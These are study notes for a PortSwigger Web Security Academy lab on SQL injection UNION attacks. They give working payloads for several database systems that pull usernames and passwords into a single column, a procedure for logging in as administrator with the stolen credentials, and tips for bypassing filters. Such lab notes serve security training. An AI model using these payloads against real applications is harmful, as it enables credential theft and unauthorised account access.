---
title: "UNION Attack to Extract Multiple Values in One Column | PortSwigger"
description: >-
  UNION Attack to Extract Multiple Values in One Column notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# UNION Attack to Extract Multiple Values in One Column

### SQL Injection UNION Attack, Retrieving Multiple Values in a Single Column

{% embed URL="https://portswigger.net/web-security/SQL-injection/union-attacks/lab-retrieve-multiple-values-in-single-column" %}

**Objective:** recover `username` and `password` concatenated in a single column and then authenticate in `administrator`.

#### (1) Quick Prerequisites

* Know the **number of columns** returned by the query (see `ORDER BY` / `UNION NULL` tests).
* Identify which output column(s) are returned in the response (visible constants).

#### 2) Example Payloads (depending on DBMS)

> Adjust the number of columns (`NULL`/constant) to match the vulnerable query.

* **Oracle / PostgreSQL (concat by `||`) — typical request 2 columns:**

```sql
' UNION SELECT NULL, username||':'||password FROM users-- -
```

* **MySQL (CONCAT) - 2 columns:**

```sql
' UNION SELECT NULL, CONCAT(username, ':', password) FROM users-- -
```

* **MSSQL (CONCAT or +) - 2 columns:**

```sql
' UNION SELECT NULL, CONCAT(username, ':', password) FROM users-- -
```

ou

```sql
' UNION SELECT NULL, username + ':' + password FROM users-- -
```

* **If the original request has 3 columns (e.g.):**

{% code overflow="wrap" %}
```sql
' UNION SELECT NULL, NULL, username||':'||password FROM users-- -    -- Oracle/Postgres
```
{% endcode %}

* **If types are incompatible** (UNION error): force conversion/casting:
  * PostgreSQL: `username::text`
  * MySQL: `CAST(username AS CHAR)`
  * Oracle: `TO_CHAR(username)`

#### 3) Concise Procedure

1. Determine `N` columns (`ORDER BY 1..N`).
2. Confirm `UNION SELECT` with `NULL`/constants.
3. Inject the concatenation payload adapted to the DBMS and the number of columns.
4. Find the `username:password` lines in the response.
5. Identify the `administrator:...` entry and use these credentials to log in to the authentication page.

#### 4) Practical Notes

* If passwords are hashed (e.g. bcrypt), direct use for login will fail; you will then need to crack the password if allowed or confirm that passwords are stored in cleartext (high security incident).
* If the application only displays one column, concatenation is the right approach; if it renders several columns, prefer `UNION SELECT username, password` for clarity.
* If `UNION` is filtered, try variations in spacing/comments or functions (`CONCAT`, `CHR`/`CHAR`) to bypass filters.
